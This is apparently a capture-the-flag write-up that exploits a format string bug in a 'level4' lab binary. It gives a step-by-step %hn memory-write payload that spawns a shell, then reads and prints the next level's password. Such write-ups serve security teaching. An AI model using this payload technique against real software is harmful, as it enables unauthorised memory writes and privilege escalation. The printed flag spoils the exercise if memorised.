# Overview
This guide describes the process used to exploit a format string vulnerability in the `level4` executable. The vulnerability allows arbitrary memory read and write due to unsafe usage of `printf(buffer)`.

The objective is to overwrite a specific memory location so that it matches a required magic value, ultimately triggering privilege escalation and execution of `system("/bin/sh")`.

# Exploit

The `level4` binary contains a format string vulnerability caused by passing user input directly into `printf`.

Because the format string is fully user-controlled, it is possible to:

- leak stack memory to determine argument layout
- identify the correct stack offset for controlled input
- perform arbitrary memory writes using `%n` / `%hn`

---

# Type of Exploit

## Format String Vulnerability

The vulnerability is caused by an unsafe call to `printf` where the user input is interpreted as the format string:

```c
printf(buffer);
```

Instead of a secure implementation such as:

```c
printf("%s", buffer);
```

This allows attacker-controlled format specifiers to be executed by the program, including:

- `%x` → leak stack values and memory contents
- `%p` → leak pointer addresses
- `%n` / `%hn` → write the number of printed characters into memory

# Step by step

## Step 0 – Execute the Binary with Random Input

The executable should first be tested using arbitrary input in order to observe its behavior.

Example:

```bash
./level4
AAAA.%x.%x.%x.%x.%x.%x
```

The output confirms that format specifiers are being interpreted, indicating a format string vulnerability.

---

## Step 1 – Identify the Format String Vulnerability

The program uses user input directly as the format string in `printf`:

```c
printf(buffer);
```

This allows the attacker to:

- Read stack memory using `%x`
- Locate argument positions
- Write to memory using `%n` / `%hn`

---

## Step 2 – Identify Target Address and Value

### Target Memory Address

The variable to overwrite is located at:

```text
0x08049810
```

### Required Value

The value that must be written is:

```text
0x01025544
```

This is confirmed through static analysis of the binary.

---

## Step 3 – Determine Stack Offset

Stack offset is determined using format string probing.

Example input:

```bash
./level4
AAAA.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x.%x
```

The output shows:

```text
41414141
```

at position:

```text
12
```

Therefore, the correct offset is:

```text
12
```

---

## Step 4 – Analyze Write Strategy

Direct writing of `0x01025544` is not feasible due to large memory requirements.

Therefore, the value is split into two 2-byte writes using `%hn`.

### Value Breakdown

| Part | Value | Decimal |
|---|---|---|
| High bytes | `0x0102` | 258 |
| Low bytes | `0x5544` | 21828 |

---

## Step 5 – Address Layout

Two consecutive addresses are used for partial writes:

```text
\x10\x98\x04\x08   (low half)
\x12\x98\x04\x08   (high half)
```

These target:

- lower 2 bytes
- upper 2 bytes

of the same variable.

---

## Step 6 – Calculate Padding

### First Write

To write `0x0102` (258):

- 2 addresses = 8 bytes already printed
- required padding = 250

```text
%250c
```

---

### Second Write

To reach `0x5544` (21828):

```text
21828 - 258 = 21570
```

```text
%21570c
```

---

## Step 7 – Construct Payload

The payload uses:

| Component | Purpose |
|---|---|
| `\x12\x98\x04\x08` | High half target address |
| `\x10\x98\x04\x08` | Low half target address |
| `%250c` | Padding for first write |
| `%12$hn` | Write 258 |
| `%21570c` | Padding for second write |
| `%13$hn` | Write final value |

Final payload:

```bash
(python -c 'print "\x12\x98\x04\x08" + "\x10\x98\x04\x08" + "%250c" + "%12$hn" + "%21570c" + "%13$hn"'; cat) | ./level4
```

---

## Step 8 – Execute Exploit

Run the payload in the terminal:

```bash
(python -c 'print "\x12\x98\x04\x08" + "\x10\x98\x04\x08" + "%250c" + "%12$hn" + "%21570c" + "%13$hn"'; cat) | ./level4
```

## Step 9 – Retrieve Password

Once privilege escalation is achieved, retrieve the next level password:

```bash
cat /home/user/level5/.pass
```
# Pass

```
0f99ba5e9c446258a69b290407a6c60859e9c2d25b26575cafc9ae6d75e9456a
```
